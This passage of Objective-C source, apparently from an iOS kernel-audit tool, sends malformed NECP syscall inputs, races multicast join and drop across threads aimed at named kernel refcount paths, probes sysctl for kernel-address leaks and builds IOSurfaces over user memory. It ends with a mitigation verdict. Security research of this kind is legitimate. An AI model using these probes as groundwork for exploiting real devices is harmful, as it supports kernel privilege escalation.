            bad0[0] = 0xcb;
            errno = 0;
            badTlv0Rc = necpActionFn(nfd, 1, badCid0, sizeof(badCid0), bad0, 8);
            badTlv0Err = (badTlv0Rc >= 0) ? 0 : errno;
            if (badTlv0Rc >= 0) necpActionFn(nfd, 2, badCid0, sizeof(badCid0), NULL, 0);

            uint8_t badBig[16] = {0};
            badBig[0] = 0xcb;
            uint32_t bigLen = 0xfffffff0U;
            memcpy(badBig + 1, &bigLen, 4);
            errno = 0;
            badTlvBigRc = necpActionFn(nfd, 1, badCidBig, sizeof(badCidBig), badBig, sizeof(badBig));
            badTlvBigErr = (badTlvBigRc >= 0) ? 0 : errno;
            if (badTlvBigRc >= 0) necpActionFn(nfd, 2, badCidBig, sizeof(badCidBig), NULL, 0);

            uint8_t udpBuf[128] = {0};
            size_t uPos = 0;
            struct sockaddr_in uLsa, uRsa;
            memset(&uLsa, 0, sizeof(uLsa));
            uLsa.sin_len = sizeof(uLsa); uLsa.sin_family = AF_INET; uLsa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
            memset(&uRsa, 0, sizeof(uRsa));
            uRsa.sin_len = sizeof(uRsa); uRsa.sin_family = AF_INET; uRsa.sin_port = htons(53); uRsa.sin_addr.s_addr = htonl(0x01010101U);
            uint32_t uLen = 28, pLenU = 1;
            udpBuf[uPos++] = 200; memcpy(udpBuf + uPos, &uLen, 4); uPos += 4; memcpy(udpBuf + uPos, &uLsa, sizeof(uLsa)); uPos += 28;
            udpBuf[uPos++] = 201; memcpy(udpBuf + uPos, &uLen, 4); uPos += 4; memcpy(udpBuf + uPos, &uRsa, sizeof(uRsa)); uPos += 28;
            udpBuf[uPos++] = 230; memcpy(udpBuf + uPos, &pLenU, 4); uPos += 4; udpBuf[uPos++] = IPPROTO_UDP;
            errno = 0;
            udpAddRc = necpActionFn(nfd, 1, udpCid, sizeof(udpCid), udpBuf, uPos);
            udpAddErr = (udpAddRc >= 0) ? 0 : errno;
            if (udpAddRc >= 0) {
                uint8_t uRes[256] = {0}, uNex[64] = {0};
                errno = 0;
                udpResRc = necpActionFn(nfd, 4, udpCid, sizeof(udpCid), uRes, sizeof(uRes));
                udpResErr = (udpResRc >= 0) ? 0 : errno;
                errno = 0;
                udpNexRc = necpActionFn(nfd, 6, udpCid, sizeof(udpCid), uNex, sizeof(uNex));
                udpNexErr = (udpNexRc >= 0) ? 0 : errno;

                int usfd = socket(AF_INET, SOCK_DGRAM, 0);
                if (usfd >= 0) {
                    setsockopt(usfd, SOL_SOCKET, 0x1111, udpCid, sizeof(udpCid));
                    connect(usfd, (struct sockaddr *)&uRsa, sizeof(uRsa));
                    uint8_t ufBuf[64] = {0}, unBuf[64] = {0};
                    errno = 0;
                    udpPostFlowRc = necpActionFn(nfd, 17, udpCid, sizeof(udpCid), ufBuf, sizeof(ufBuf));
                    udpPostFlowErr = (udpPostFlowRc >= 0) ? 0 : errno;
                    errno = 0;
                    udpPostNexRc = necpActionFn(nfd, 6, udpCid, sizeof(udpCid), unBuf, sizeof(unBuf));
                    udpPostNexErr = (udpPostNexRc >= 0) ? 0 : errno;
                    close(usfd);
                }
                necpActionFn(nfd, 2, udpCid, sizeof(udpCid), NULL, 0);
            }
        }
        int mc4ChurnOk = 0, mc6ChurnOk = 0, mc4SrcOk = 0, mc6GrpOk = 0;
        int mc4BlkOk = 0, mc6SrcOk = 0, mc4RaceOk = 0, mc6RaceOk = 0;
        {
            int m4 = socket(AF_INET, SOCK_DGRAM, 0);
            if (m4 >= 0) {
                struct ip_mreq mr4;
                memset(&mr4, 0, sizeof(mr4));
                inet_pton(AF_INET, "224.0.0.251", &mr4.imr_multiaddr);
                mr4.imr_interface.s_addr = htonl(INADDR_LOOPBACK);
                errno = 0;
                mc4AddRc = setsockopt(m4, IPPROTO_IP, IP_ADD_MEMBERSHIP, &mr4, sizeof(mr4));
                mc4AddErr = (mc4AddRc == 0) ? 0 : errno;
                if (mc4AddRc == 0) {
#ifdef IP_BLOCK_SOURCE
                    struct ip_mreq_source blk4;
                    memset(&blk4, 0, sizeof(blk4));
                    blk4.imr_multiaddr = mr4.imr_multiaddr;
                    inet_pton(AF_INET, "127.0.0.3", &blk4.imr_sourceaddr);
                    blk4.imr_interface.s_addr = htonl(INADDR_LOOPBACK);
                    if (setsockopt(m4, IPPROTO_IP, IP_BLOCK_SOURCE, &blk4, sizeof(blk4)) == 0) {
                        mc4BlkOk++;
                        setsockopt(m4, IPPROTO_IP, IP_UNBLOCK_SOURCE, &blk4, sizeof(blk4));
                    }
#endif
                }
                errno = 0;
                mc4DropRc = setsockopt(m4, IPPROTO_IP, IP_DROP_MEMBERSHIP, &mr4, sizeof(mr4));
                mc4DropErr = (mc4DropRc == 0) ? 0 : errno;

                // Source-filter membership check (in_mcast old#8280 / igmp old#8199 path)
                struct ip_mreq_source ms4;
                memset(&ms4, 0, sizeof(ms4));
                inet_pton(AF_INET, "239.255.1.1", &ms4.imr_multiaddr);
                inet_pton(AF_INET, "127.0.0.2", &ms4.imr_sourceaddr);
                ms4.imr_interface.s_addr = htonl(INADDR_LOOPBACK);
                if (setsockopt(m4, IPPROTO_IP, IP_ADD_SOURCE_MEMBERSHIP, &ms4, sizeof(ms4)) == 0) {
                    mc4SrcOk++;
                    setsockopt(m4, IPPROTO_IP, IP_DROP_SOURCE_MEMBERSHIP, &ms4, sizeof(ms4));
                }
                close(m4);
            }
            // Bounded 16x multicast join/close churn (in_mcast/igmp dtle path)
            for (int mi = 0; mi < 16; mi++) {
                int c4 = socket(AF_INET, SOCK_DGRAM, 0);
                if (c4 >= 0) {
                    struct ip_mreq cm4;
                    memset(&cm4, 0, sizeof(cm4));
                    cm4.imr_multiaddr.s_addr = htonl(0xefff0101U + (uint32_t)mi);
                    cm4.imr_interface.s_addr = htonl(INADDR_LOOPBACK);
                    if (setsockopt(c4, IPPROTO_IP, IP_ADD_MEMBERSHIP, &cm4, sizeof(cm4)) == 0) {
                        mc4ChurnOk++;
                        if (mi & 1) setsockopt(c4, IPPROTO_IP, IP_DROP_MEMBERSHIP, &cm4, sizeof(cm4));
                    }
                    close(c4);
                }
            }
            // Bounded 24x shared-group concurrent IPv4 join/drop/close (igmp_flush_relq / in_joingroup refcnt path)
            {
                dispatch_queue_t mQ = dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0);
                for (int ri = 0; ri < 24; ri++) {
                    int sA = socket(AF_INET, SOCK_DGRAM, 0);
                    int sB = socket(AF_INET, SOCK_DGRAM, 0);
                    if (sA >= 0 && sB >= 0) {
                        struct ip_mreq rm4;
                        memset(&rm4, 0, sizeof(rm4));
                        inet_pton(AF_INET, "239.255.2.2", &rm4.imr_multiaddr);
                        rm4.imr_interface.s_addr = htonl(INADDR_LOOPBACK);
                        setsockopt(sA, IPPROTO_IP, IP_ADD_MEMBERSHIP, &rm4, sizeof(rm4));
                        setsockopt(sB, IPPROTO_IP, IP_ADD_MEMBERSHIP, &rm4, sizeof(rm4));
                        __block atomic_int mGate = 0;
                        __block int bOk = 0;
                        dispatch_group_t mGrp = dispatch_group_create();
                        dispatch_group_async(mGrp, mQ, ^{
                            atomic_store_explicit(&mGate, 1, memory_order_release);
                            while (atomic_load_explicit(&mGate, memory_order_acquire) < 2) {
                            }
                            if (ri & 1) setsockopt(sB, IPPROTO_IP, IP_DROP_MEMBERSHIP, &rm4, sizeof(rm4));
                            close(sB);
                            bOk = 1;
                        });
                        while (atomic_load_explicit(&mGate, memory_order_acquire) < 1) {
                        }
                        atomic_store_explicit(&mGate, 2, memory_order_release);
                        if (!(ri & 1)) setsockopt(sA, IPPROTO_IP, IP_DROP_MEMBERSHIP, &rm4, sizeof(rm4));
                        close(sA);
                        dispatch_group_wait(mGrp, DISPATCH_TIME_FOREVER);
                        mc4RaceOk += bOk;
                    } else {
                        if (sA >= 0) close(sA);
                        if (sB >= 0) close(sB);
                    }
                }
            }
            int m6 = socket(AF_INET6, SOCK_DGRAM, 0);
            if (m6 >= 0) {
                struct ipv6_mreq mr6;
                memset(&mr6, 0, sizeof(mr6));
                inet_pton(AF_INET6, "ff02::fb", &mr6.ipv6mr_multiaddr);
                mr6.ipv6mr_interface = if_nametoindex("lo0");
                errno = 0;
                mc6JoinRc = setsockopt(m6, IPPROTO_IPV6, IPV6_JOIN_GROUP, &mr6, sizeof(mr6));
                mc6JoinErr = (mc6JoinRc == 0) ? 0 : errno;
                errno = 0;
                mc6LeaveRc = setsockopt(m6, IPPROTO_IPV6, IPV6_LEAVE_GROUP, &mr6, sizeof(mr6));
                mc6LeaveErr = (mc6LeaveRc == 0) ? 0 : errno;

                struct group_req gr6;
                memset(&gr6, 0, sizeof(gr6));
                gr6.gr_interface = if_nametoindex("lo0");
                struct sockaddr_in6 *s6 = (struct sockaddr_in6 *)&gr6.gr_group;
                s6->sin6_len = sizeof(*s6);
                s6->sin6_family = AF_INET6;
                inet_pton(AF_INET6, "ff02::1:ff00:55", &s6->sin6_addr);
                if (setsockopt(m6, IPPROTO_IPV6, MCAST_JOIN_GROUP, &gr6, sizeof(gr6)) == 0) {
                    mc6GrpOk++;
                    setsockopt(m6, IPPROTO_IPV6, MCAST_LEAVE_GROUP, &gr6, sizeof(gr6));
                }
#ifdef MCAST_JOIN_SOURCE_GROUP
                struct group_source_req gsr6;
                memset(&gsr6, 0, sizeof(gsr6));
                gsr6.gsr_interface = if_nametoindex("lo0");
                struct sockaddr_in6 *g6 = (struct sockaddr_in6 *)&gsr6.gsr_group;
                g6->sin6_len = sizeof(*g6);
                g6->sin6_family = AF_INET6;
                inet_pton(AF_INET6, "ff02::1:ff00:56", &g6->sin6_addr);
                struct sockaddr_in6 *src6 = (struct sockaddr_in6 *)&gsr6.gsr_source;
                src6->sin6_len = sizeof(*src6);
                src6->sin6_family = AF_INET6;
                inet_pton(AF_INET6, "::1", &src6->sin6_addr);
                if (setsockopt(m6, IPPROTO_IPV6, MCAST_JOIN_SOURCE_GROUP, &gsr6, sizeof(gsr6)) == 0) {
                    mc6SrcOk++;
                    setsockopt(m6, IPPROTO_IPV6, MCAST_LEAVE_SOURCE_GROUP, &gsr6, sizeof(gsr6));
                }
#endif
                close(m6);
            }
            for (int mi = 0; mi < 16; mi++) {
                int c6 = socket(AF_INET6, SOCK_DGRAM, 0);
                if (c6 >= 0) {
                    struct ipv6_mreq cm6;
                    memset(&cm6, 0, sizeof(cm6));
                    inet_pton(AF_INET6, "ff02::200", &cm6.ipv6mr_multiaddr);
                    cm6.ipv6mr_multiaddr.s6_addr[15] = (uint8_t)(0x10 + mi);
                    cm6.ipv6mr_interface = if_nametoindex("lo0");
                    if (setsockopt(c6, IPPROTO_IPV6, IPV6_JOIN_GROUP, &cm6, sizeof(cm6)) == 0) {
                        mc6ChurnOk++;
                        if (mi & 1) setsockopt(c6, IPPROTO_IPV6, IPV6_LEAVE_GROUP, &cm6, sizeof(cm6));
                    }
                    close(c6);
                }
            }
            // Bounded 24x shared-group concurrent IPv6 join/leave/close (in6m_remref / mld_flush_relq path)
            {
                dispatch_queue_t m6Q = dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0);
                unsigned loIdx = if_nametoindex("lo0");
                for (int ri = 0; ri < 24; ri++) {
                    int s6A = socket(AF_INET6, SOCK_DGRAM, 0);
                    int s6B = socket(AF_INET6, SOCK_DGRAM, 0);
                    if (s6A >= 0 && s6B >= 0) {
                        struct ipv6_mreq rm6;
                        memset(&rm6, 0, sizeof(rm6));
                        inet_pton(AF_INET6, "ff02::201", &rm6.ipv6mr_multiaddr);
                        rm6.ipv6mr_interface = loIdx;
                        setsockopt(s6A, IPPROTO_IPV6, IPV6_JOIN_GROUP, &rm6, sizeof(rm6));
                        setsockopt(s6B, IPPROTO_IPV6, IPV6_JOIN_GROUP, &rm6, sizeof(rm6));
                        __block atomic_int m6Gate = 0;
                        __block int b6Ok = 0;
                        dispatch_group_t m6Grp = dispatch_group_create();
                        dispatch_group_async(m6Grp, m6Q, ^{
                            atomic_store_explicit(&m6Gate, 1, memory_order_release);
                            while (atomic_load_explicit(&m6Gate, memory_order_acquire) < 2) {
                            }
                            if (ri & 1) setsockopt(s6B, IPPROTO_IPV6, IPV6_LEAVE_GROUP, &rm6, sizeof(rm6));
                            close(s6B);
                            b6Ok = 1;
                        });
                        while (atomic_load_explicit(&m6Gate, memory_order_acquire) < 1) {
                        }
                        atomic_store_explicit(&m6Gate, 2, memory_order_release);
                        if (!(ri & 1)) setsockopt(s6A, IPPROTO_IPV6, IPV6_LEAVE_GROUP, &rm6, sizeof(rm6));
                        close(s6A);
                        dispatch_group_wait(m6Grp, DISPATCH_TIME_FOREVER);
                        mc6RaceOk += b6Ok;
                    } else {
                        if (s6A >= 0) close(s6A);
                        if (s6B >= 0) close(s6B);
                    }
                }
            }
        }
        // 27.3 NECP resolve-preservation across interface-property update + mismatched ifindex flow-add check
        int necp27Add = -1, necp27Res1 = -1, necp27Upd = -1, necp27UpdErr = 0, necp27Res2 = -1, necp27ResEq = -1;
        int necp27Flow = -1, necp27FlowErr = 0, necp27LoFlow = -1, necp27LoFlowErr = 0;
        if (nfd >= 0 && necpActionFn) {
            uuid_t c27 = {0};
            uint8_t b27[128] = {0};
            size_t p27 = 0;
            struct sockaddr_in l27, r27;
            memset(&l27, 0, sizeof(l27)); l27.sin_len = sizeof(l27); l27.sin_family = AF_INET; l27.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
            memset(&r27, 0, sizeof(r27)); r27.sin_len = sizeof(r27); r27.sin_family = AF_INET; r27.sin_port = htons(443); r27.sin_addr.s_addr = htonl(0x01010101U);
            uint32_t sLen27 = 28, iLen27 = 4, reqIf = 999U;
            b27[p27++] = 200; memcpy(b27 + p27, &sLen27, 4); p27 += 4; memcpy(b27 + p27, &l27, 28); p27 += 28;
            b27[p27++] = 201; memcpy(b27 + p27, &sLen27, 4); p27 += 4; memcpy(b27 + p27, &r27, 28); p27 += 28;
            b27[p27++] = 4; memcpy(b27 + p27, &iLen27, 4); p27 += 4; memcpy(b27 + p27, &reqIf, 4); p27 += 4;
            necp27Add = necpActionFn(nfd, 1, c27, sizeof(c27), b27, p27);
            if (necp27Add >= 0) {
                uint8_t rBuf1[256] = {0}, rBuf2[256] = {0}, fBuf27[64] = {0};
                necp27Res1 = necpActionFn(nfd, 4, c27, sizeof(c27), rBuf1, sizeof(rBuf1));
                errno = 0;
                necp27Upd = necpActionFn(nfd, 5, c27, sizeof(c27), rBuf1, sizeof(rBuf1));
                necp27UpdErr = (necp27Upd >= 0) ? 0 : errno;
                necp27Res2 = necpActionFn(nfd, 4, c27, sizeof(c27), rBuf2, sizeof(rBuf2));
                if (necp27Res1 > 0 && necp27Res1 == necp27Res2) {
                    necp27ResEq = (memcmp(rBuf1, rBuf2, (size_t)necp27Res1) == 0) ? 1 : 0;
                }
                errno = 0;
                necp27Flow = necpActionFn(nfd, 17, c27, sizeof(c27), fBuf27, sizeof(fBuf27));
                necp27FlowErr = (necp27Flow >= 0) ? 0 : errno;
                necpActionFn(nfd, 2, c27, sizeof(c27), NULL, 0);
            }
            // Same sequence with lo0 ifindex
            uuid_t c27Lo = {0};
            uint32_t loIf27 = if_nametoindex("lo0");
            if (loIf27 && p27 >= 4) {
                memcpy(b27 + p27 - 4, &loIf27, 4);
                if (necpActionFn(nfd, 1, c27Lo, sizeof(c27Lo), b27, p27) >= 0) {
                    uint8_t rLo[256] = {0}, fLo[64] = {0};
                    necpActionFn(nfd, 4, c27Lo, sizeof(c27Lo), rLo, sizeof(rLo));
                    errno = 0;
                    necp27LoFlow = necpActionFn(nfd, 17, c27Lo, sizeof(c27Lo), fLo, sizeof(fLo));
                    necp27LoFlowErr = (necp27LoFlow >= 0) ? 0 : errno;
                    necpActionFn(nfd, 2, c27Lo, sizeof(c27Lo), NULL, 0);
                }
            }
            // 27.3b1 NECP cross-ifindex flow add mismatch + SO_NECP_CLIENTUUID + remove/re-add flow
            int cxRes = -1, cxMisFl = -1, cxMisErr = 0, cxSo = -1, cxSoErr = 0, cxUpd = -1, cxUpdErr = 0, cxRemFl = -1, cxRemErr = 0, cxReFl = -1, cxReErr = 0;
            uint32_t en0If = if_nametoindex("en0");
            uint32_t priIf = en0If ? en0If : loIf27;
            uint32_t altIf = (en0If && loIf27) ? loIf27 : 999U;
            if (priIf && p27 >= 4) {
                uuid_t cCx = {0};
                memcpy(b27 + p27 - 4, &priIf, 4);
                if (necpActionFn(nfd, 1, cCx, sizeof(cCx), b27, p27) >= 0) {
                    uint8_t rCx[256] = {0};
                    cxRes = necpActionFn(nfd, 4, cCx, sizeof(cCx), rCx, sizeof(rCx));
                    int cs = socket(AF_INET, SOCK_DGRAM, 0);
                    if (cs >= 0) {
                        errno = 0;
                        cxSo = setsockopt(cs, SOL_SOCKET, 0x1111, cCx, sizeof(cCx));
                        cxSoErr = (cxSo == 0) ? 0 : errno;
                    }
                    uint8_t misFl[64] = {0};
                    uint32_t flOff = 0;
                    uint32_t iLenM = 4;
                    misFl[flOff++] = 4; memcpy(misFl + flOff, &iLenM, 4); flOff += 4; memcpy(misFl + flOff, &altIf, 4); flOff += 4;
                    errno = 0;
                    cxMisFl = necpActionFn(nfd, 17, cCx, sizeof(cCx), misFl, flOff);
                    cxMisErr = (cxMisFl >= 0) ? 0 : errno;
                    errno = 0;
                    cxUpd = necpActionFn(nfd, 5, cCx, sizeof(cCx), rCx, sizeof(rCx));
                    cxUpdErr = (cxUpd >= 0) ? 0 : errno;
                    errno = 0;
                    cxRemFl = necpActionFn(nfd, 18, cCx, sizeof(cCx), NULL, 0);
                    cxRemErr = (cxRemFl >= 0) ? 0 : errno;
                    errno = 0;
                    cxReFl = necpActionFn(nfd, 17, cCx, sizeof(cCx), misFl, flOff);
                    cxReErr = (cxReFl >= 0) ? 0 : errno;
                    if (cs >= 0) close(cs);
                    necpActionFn(nfd, 2, cCx, sizeof(cCx), NULL, 0);
                }
            }
            [report appendFormat:@"  necp_cross(27.3b1): pri=%u alt=%u res=%d so=%d(%d) misFl=%d(%d) upd=%d(%d) rem=%d(%d) reFl=%d(%d)\n",
             priIf, altIf, cxRes, cxSo, cxSoErr, cxMisFl, cxMisErr, cxUpd, cxUpdErr, cxRemFl, cxRemErr, cxReFl, cxReErr];
            // Check necp_session_open / necp_match_policy symbols & action 27..35 availability
            void *symSess = dlsym(RTLD_DEFAULT, "necp_session_open");
            void *symMatch = dlsym(RTLD_DEFAULT, "necp_match_policy");
            NSMutableArray<NSString *> *hiActs = [NSMutableArray array];
            uuid_t hiCid = {0};
            if (necpActionFn(nfd, 1, hiCid, sizeof(hiCid), b27, p27) >= 0) {
                for (uint32_t ha = 27; ha <= 35; ha++) {
                    uint8_t hb[64] = {0};
                    errno = 0;
                    int hrc = necpActionFn(nfd, ha, hiCid, sizeof(hiCid), hb, sizeof(hb));
                    int herr = (hrc >= 0) ? 0 : errno;
                    if (herr != EINVAL && herr != ENOTSUP) {
                        [hiActs addObject:[NSString stringWithFormat:@"a%u=%d(%d)", ha, hrc, herr]];
                    }
                }
                necpActionFn(nfd, 2, hiCid, sizeof(hiCid), NULL, 0);
            }
            [report appendFormat:@"  necp_hi: sess=%d match=%d hiActs=[%@]\n",
             symSess != NULL, symMatch != NULL, hiActs.count ? [hiActs componentsJoinedByString:@","] : @"none"];
        }
        if (nfd >= 0) close(nfd);
        [report appendFormat:@"  necp: syms=(%d,%d) open=(fd=%d,e=%d) add=(%d,e=%d,cid0=%02x) acts=[%@] sock=%d(%d) so[0x1111=(%d,%d,g=%d/%d:%02x),0x1120=(%d,%d),0x1109=(%d,%d)]\n",
         necpOpenFn != NULL, necpActionFn != NULL, nfd, nErr, addRc, addErr, cid[0],
         [actRes componentsJoinedByString:@","],
         sockRc, sockErr, soUuidRc, soUuidErr, gUuidRc, gUuidErr, gotUuid[0],
         soListenRc, soListenErr, soAttrRc, soAttrErr];
        [report appendFormat:@"  necp_ep: add=%d(%d) res=%d(%d,t=0x%02x) flow=%d(%d) nex16=%d(%d) nex64=%d(%d) remF=%d(%d) listen=%d(%d) conn=%d(%d) extra=[%@] | tlvBad=[z=%d(%d),big=%d(%d)] udp=[add=%d(%d),res=%d(%d),nex=%d(%d),pf=%d(%d),pn=%d(%d)] mcast=[v4=%d(%d)/%d(%d):s%d/b%d/c%d/r%d,v6=%d(%d)/%d(%d):g%d/s%d/c%d/r%d] | n27_3=[add=%d,r1=%d,u=%d(%d),r2=%d,eq=%d,fl=%d(%d),loFl=%d(%d)]\n",
         epAddRc, epAddErr, epResLen, epResErr, epResTag, epFlowRc, epFlowErr, epNex16Rc, epNex16Err,
         epNex64Rc, epNex64Err, epRemFlowRc, epRemFlowErr, epListenRc, epListenErr, epConnRc, epConnErr,
         [epActs componentsJoinedByString:@","],
         badTlv0Rc, badTlv0Err, badTlvBigRc, badTlvBigErr, udpAddRc, udpAddErr, udpResRc, udpResErr, udpNexRc, udpNexErr,
         udpPostFlowRc, udpPostFlowErr, udpPostNexRc, udpPostNexErr,
         mc4AddRc, mc4AddErr, mc4DropRc, mc4DropErr, mc4SrcOk, mc4BlkOk, mc4ChurnOk, mc4RaceOk,
         mc6JoinRc, mc6JoinErr, mc6LeaveRc, mc6LeaveErr, mc6GrpOk, mc6SrcOk, mc6ChurnOk, mc6RaceOk,
         necp27Add, necp27Res1, necp27Upd, necp27UpdErr, necp27Res2, necp27ResEq, necp27Flow, necp27FlowErr, necp27LoFlow, necp27LoFlowErr];
    }

    [report appendString:@"\n--- Phase 3E: Kernel Layout & Sysctl Boundary Audit ---\n"];
    {
        [KPLog.shared setBreadcrumb:@"kernel:infoleak_sysctl"];
        const char *scNames[] = {
            "kern.boottime", "kern.osversion", "kern.version", "kern.maxvnodes",
            "kern.num_vnodes", "vm.pagesize", "vm.page_free_count", "hw.memsize"
        };
        NSMutableArray<NSString *> *scHits = [NSMutableArray array];
        for (size_t si = 0; si < sizeof(scNames) / sizeof(scNames[0]); si++) {
            uint8_t sbuf[256] = {0};
            size_t ssz = sizeof(sbuf);
            errno = 0;
            int rc = sysctlbyname(scNames[si], sbuf, &ssz, NULL, 0);
            int err = (rc == 0) ? 0 : errno;
            uint64_t q0 = 0;
            if (rc == 0 && ssz >= 8) memcpy(&q0, sbuf, 8);
            else if (rc == 0 && ssz >= 4) memcpy(&q0, sbuf, 4);
            [scHits addObject:[NSString stringWithFormat:@"%s=(%d/%d,sz=%zu,q0=0x%llx)",
                               scNames[si], rc, err, ssz, (unsigned long long)q0]];
        }
        int mibProc[4] = { CTL_KERN, KERN_PROC, KERN_PROC_PID, getpid() };
        uint8_t kproc[1024] = {0};
        size_t kprocSz = sizeof(kproc);
        errno = 0;
        int kpRc = sysctl(mibProc, 4, kproc, &kprocSz, NULL, 0);
        int kpErr = (kpRc == 0) ? 0 : errno;
        uint64_t kpAddr0 = 0;
        if (kpRc == 0 && kprocSz >= 24) memcpy(&kpAddr0, kproc + 16, 8);
        vm_address_t recAddr = 0x100000000ULL;
        vm_size_t recSz = 0;
        natural_t recDepth = 0;
        vm_region_submap_info_data_64_t recInfo = {0};
        mach_msg_type_number_t recCnt = VM_REGION_SUBMAP_INFO_COUNT_64;
        kern_return_t recKr = vm_region_recurse_64(mach_task_self(), &recAddr, &recSz, &recDepth, (vm_region_recurse_info_t)&recInfo, &recCnt);
        [report appendFormat:@"  sysctl_info: [%@] | kproc=(%d/%d,sz=%zu,q16=0x%llx) | vm_recurse=(0x%x,obj=0x%x,depth=%u)\n",
         [scHits componentsJoinedByString:@", "], kpRc, kpErr, kprocSz, (unsigned long long)kpAddr0,
         (unsigned)recKr, recInfo.object_id, (unsigned)recDepth];
    }

    [report appendString:@"\n--- Phase 3F: IOSurface x420 Geometry & User-Address Audit ---\n"];
    {
        [KPLog.shared setBreadcrumb:@"kernel:x420_geom_matrix"];
        const int dims[] = { 32, 64, 96, 128, 192, 256 };
        NSMutableArray<NSString *> *gHits = [NSMutableArray array];
        for (size_t di = 0; di < sizeof(dims) / sizeof(dims[0]); di++) {
            int d = dims[di];
            IOSurfaceRef gs = IOSurfaceCreate((__bridge CFDictionaryRef)@{
                (__bridge NSString *)kIOSurfaceWidth: @(d),
                (__bridge NSString *)kIOSurfaceHeight: @(d),
                (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420')
            });
            if (gs) {
                size_t gsz = IOSurfaceGetAllocSize(gs);
                size_t gpl = IOSurfaceGetPlaneCount(gs);
                size_t gbpr = IOSurfaceGetBytesPerRow(gs);
                [gHits addObject:[NSString stringWithFormat:@"%d=(sz=%zu,pl=%zu,bpr=%zu)", d, gsz, gpl, gbpr]];
                CFRelease(gs);
            } else {
                [gHits addObject:[NSString stringWithFormat:@"%d=nil", d]];
            }
        }
        vm_address_t uAddr = 0;
        size_t uSz = 131072;
        kern_return_t uAlloc = vm_allocate(mach_task_self(), &uAddr, uSz, VM_FLAGS_ANYWHERE);
        int uSurfOk = 0;
        uint32_t uSurfId = 0;
        size_t uSurfSz = 0, uSurfPl = 0;
        kern_return_t uLk = KERN_INVALID_ARGUMENT;
        mach_port_t uPort = MACH_PORT_NULL;
        if (uAlloc == KERN_SUCCESS && uAddr) {
            memset((void *)uAddr, 0x3a, uSz);
            IOSurfaceRef us = IOSurfaceCreate((__bridge CFDictionaryRef)@{
                (__bridge NSString *)kIOSurfaceWidth: @128,
                (__bridge NSString *)kIOSurfaceHeight: @128,
                (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                @"IOSurfaceAddress": @((uint64_t)uAddr),
                (__bridge NSString *)kIOSurfaceAllocSize: @(uSz)
            });
            if (us) {
                uSurfOk = 1;
                uSurfId = IOSurfaceGetID(us);
                uSurfSz = IOSurfaceGetAllocSize(us);
                uSurfPl = IOSurfaceGetPlaneCount(us);
                uLk = IOSurfaceLock(us, kIOSurfaceLockReadOnly, NULL);
                if (uLk == KERN_SUCCESS) IOSurfaceUnlock(us, kIOSurfaceLockReadOnly, NULL);
                uPort = IOSurfaceCreateMachPort(us);
                if (uPort != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), uPort);
                CFRelease(us);
            }
            vm_deallocate(mach_task_self(), uAddr, uSz);
        }
        [report appendFormat:@"  x420_geom: [%@] | uPtr128=(alloc=0x%x,ok=%d,id=%u,sz=%zu,pl=%zu,lk=0x%x,port=%d)\n",
         [gHits componentsJoinedByString:@", "], (unsigned)uAlloc, uSurfOk, uSurfId, uSurfSz, uSurfPl,
         (unsigned)uLk, uPort != MACH_PORT_NULL];
    }

    [report appendString:@"\n--- Phase 4: Architecture Note (A17 Pro / T8130) ---\n"];
    [report appendString:@"  SPTM/TXM + PAC + kalloc_type isolate pipebuf/IOSurface from ZONE_HEAP objects.\n"];
    [report appendString:@"  Single-app uid=501 path requires valid container/XPC surface + typed object alignment.\n"];
    [report appendString:@"\nVERDICT: MITIGATIONS_AUDITED\n"];
    return report;
}

@end
